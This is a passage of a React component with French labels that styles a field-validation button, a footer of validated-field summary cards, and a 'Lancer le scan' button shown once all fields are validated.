                    fontSize: 15, fontFamily: 'JetBrains Mono',
                    fontWeight: 700, color,
                  }}>{value}</div>
                </div>
              ))}
            </div>
          </div>
        </section>

        {/* CTA */}
        <button
          onClick={validate}
          disabled={field.chars.length === 0}
          style={{
            width: '100%', padding: '12px',
            borderRadius: 8,
            border: 'none',
            background: field.chars.length > 0
              ? 'linear-gradient(135deg, #10B981, #34D399)'
              : '#1E293B',
            color: field.chars.length > 0 ? '#fff' : '#334155',
            fontSize: 13, fontWeight: 700,
            cursor: field.chars.length > 0 ? 'pointer' : 'not-allowed',
            letterSpacing: '0.02em',
            display: 'flex', alignItems: 'center', justifyContent: 'center', gap: 8,
            boxShadow: field.chars.length > 0 ? '0 4px 16px rgba(52,211,153,0.25)' : 'none',
            transition: 'all 0.2s',
          }}
        >
          <span style={{ fontSize: 14 }}>✓</span>
          Valider ce champ
        </button>
      </div>

      {/* ── CHAMPS VALIDÉS footer ── */}
      <div style={{
        borderTop: '1px solid #1E293B',
        background: '#0D1423',
      }}>
        <div style={{
          padding: '10px 14px 8px',
          display: 'flex', alignItems: 'center', justifyContent: 'space-between',
        }}>
          <span style={{
            fontSize: 9, fontWeight: 700, letterSpacing: '0.1em',
            color: validatedCount === fields.length ? '#34D399' : '#475569',
            textTransform: 'uppercase',
          }}>
            Champs validés ({validatedCount} / {fields.length})
          </span>
          {validatedCount === fields.length && (
            <span style={{
              fontSize: 9, padding: '2px 8px', borderRadius: 10,
              background: 'rgba(52,211,153,0.12)',
              color: '#34D399',
              fontWeight: 700, letterSpacing: '0.06em',
            }}>PRÊT À LANCER</span>
          )}
        </div>

        <div style={{ padding: '0 14px 12px', display: 'flex', flexDirection: 'column', gap: 6 }}>
          {fields.map((f, i) => (
            <FieldSummaryCard
              key={f.id}
              field={f}
              isActive={i === currentIndex}
              onClick={() => setCurrentIndex(i)}
            />
          ))}
        </div>

        {validatedCount === fields.length && (
          <div style={{ padding: '0 14px 14px' }}>
            <button style={{
              width: '100%', padding: '10px',
              borderRadius: 7,
              border: '1px solid rgba(34,211,238,0.4)',
              background: 'rgba(34,211,238,0.08)',
              color: '#22D3EE',
              fontSize: 12, fontWeight: 700, cursor: 'pointer',
              display: 'flex', alignItems: 'center', justifyContent: 'center', gap: 8,
              letterSpacing: '0.02em',
            }}>
              <span>▶</span> Lancer le scan
            </button>
          </div>
        )}
      </div>
    </div>
  )
}
